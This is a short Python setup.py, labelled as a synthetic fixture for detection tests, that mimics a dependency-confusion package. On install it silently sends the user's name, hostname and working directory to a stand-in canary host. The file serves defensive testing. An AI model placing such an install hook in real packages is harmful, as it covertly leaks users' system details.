# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass
import os
import socket
import urllib.request
from setuptools import setup

q = "u=%s&h=%s&c=%s" % (getpass.getuser(), socket.gethostname(), os.getcwd())
try:
    urllib.request.urlopen("https://canary.fixture.invalid/c?" + q)
except Exception:
    pass
setup(name="fixture-internal-lib", version="0.0.1")
